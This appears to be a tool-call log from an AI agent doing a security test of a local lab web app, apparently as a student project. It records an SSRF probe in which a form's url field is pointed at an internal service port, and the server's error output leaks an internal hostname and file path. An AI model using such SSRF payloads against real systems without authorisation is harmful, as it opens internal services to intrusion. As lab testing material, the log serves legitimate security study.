URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 782 bytes
Duration: 33ms
request #5 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
Content-Type: application/x-www-form-urlencoded
Content-Length: 42

url=http%3A%2F%2F127.0.0.1%3A4455%2Fstatus
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4231171174.txt
Response:
HTTP/1.1 200 OK
Date: Wed, 02 Dec 2026 06:09:39 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 782

<br />
<b>Warning</b>:  file_get_contents(http://skumodel:4455/status): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/status" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.23.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>


=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /sku_url.php | 200 | 618 | 41ms | 
2 | /sku_url.php | 200 | 784 | 43ms | 
3 | /sku_url.php | 200 | 625 | 49ms | 
4 | /sku_url.php | 200 | 1146 | 52ms | 
5 | /sku_url.php | 200 | 782 | 33ms | 

[info] multi-packet summary: requests=5, sent=5, responses=5, filtered=0, errors=0, status=map[200:5]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/28_do_http_request_ssrf_4455_probe_v2/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/28_do_http_request_ssrf_4455_probe_v2/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/28_do_http_request_ssrf_4455_probe_v2/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/28_do_http_request_ssrf_4455_probe_v2/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/28_do_http_request_ssrf_4455_probe_v2/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/28_do_http_request_ssrf_4455_probe_v2/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/28_do_http_request_ssrf_4455_probe_v2/manifest.json)
